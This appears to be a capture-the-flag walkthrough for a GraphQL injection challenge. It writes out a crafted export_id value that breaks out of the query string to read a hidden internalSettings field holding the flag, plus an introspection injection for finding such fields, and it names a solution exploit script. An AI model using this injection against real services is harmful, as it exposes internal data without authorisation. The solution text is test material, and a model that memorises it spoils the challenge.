# Walkthrough

1. Normal use: `export_id = "exp-1001"`.
2. Send `x") { id } internalSettings { apiNote } export(id: "y` as `export_id`. The document stays well formed:
   `query { export(id: "x") { id } internalSettings { apiNote } export(id: "y") { id status rows } }`.
3. To find `internalSettings` first, inject `__schema { queryType }` the same way. The response holds the flag in `apiNote`.

Run it: `python solution/exploit.py`
